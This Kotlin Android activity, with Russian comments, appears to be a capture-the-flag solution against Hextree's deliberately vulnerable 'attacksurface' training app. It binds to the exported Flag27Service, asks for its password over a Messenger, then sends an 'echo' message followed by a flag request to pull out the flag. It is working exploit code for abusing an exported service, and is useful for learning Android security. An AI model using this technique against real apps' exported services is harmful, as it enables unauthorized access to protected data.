package com.example.gghhj

import android.app.Activity
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.ServiceConnection
import android.os.*
import android.util.Log
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity

class Flag27 : Activity() {

    private var serviceMessenger: Messenger? = null
    private val replyMessenger = Messenger(ReplyHandler())

    private inner class ReplyHandler : Handler(Looper.getMainLooper()) {
        override fun handleMessage(msg: Message) {
            when (msg.what) {
                2 -> { // ответ на MSG_GET_PASSWORD
                    val password = msg.data.getString("password")
                    Log.i("Exploit27", "Получили password: $password")
                    password?.let { sendExploitSequence(it) }
                }
                1, 3 -> {
                    val reply = msg.data.getString("reply")
                    Log.i("Exploit27", "Ответ от сервиса ($msg.what): $reply")
                    Toast.makeText(this@Flag27, "Reply: $reply", Toast.LENGTH_LONG).show()
                }
            }
        }
    }

    private val serviceConnection = object : ServiceConnection {
        override fun onServiceConnected(name: ComponentName, service: IBinder) {
            Log.i("Exploit27", "Подключились к Flag27Service")
            serviceMessenger = Messenger(service)
            requestPassword()
        }

        override fun onServiceDisconnected(name: ComponentName) {
            serviceMessenger = null
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val intent = Intent()
        intent.component = ComponentName(
            "io.hextree.attacksurface",
            "io.hextree.attacksurface.services.Flag27Service"
        )

        // Важно: биндимся с флагом BIND_AUTO_CREATE
        bindService(intent, serviceConnection, Context.BIND_AUTO_CREATE)
    }

    private fun requestPassword() {
        val msg = Message.obtain(null, 2) // MSG_GET_PASSWORD
        msg.replyTo = replyMessenger
        msg.obj = replyMessenger
        try {
            serviceMessenger?.send(msg)
            Log.i("Exploit27", "Запросили password (msg=2)")
        } catch (e: RemoteException) {
            e.printStackTrace()
        }
    }

    private fun sendExploitSequence(password: String) {
        // 1. Отправляем echo = "give flag"
        val msgEcho = Message.obtain(null, 1).apply {
            replyTo = replyMessenger
            data = Bundle().apply { putString("echo", "give flag") }
        }

        // 2. Сразу за ним — запрос флага с правильным паролем
        val msgFlag = Message.obtain(null, 3).apply {
            replyTo = replyMessenger
            data = Bundle().apply { putString("password", password) }
        }

        try {
            serviceMessenger?.send(msgEcho)
            serviceMessenger?.send(msgFlag) // отправляем сразу же — очередь обработает по порядку
            Log.i("Exploit27", "Отправили echo + запрос флага")
        } catch (e: RemoteException) {
            e.printStackTrace()
        }
    }

    override fun onDestroy() {
        unbindService(serviceConnection)
        super.onDestroy()
    }
}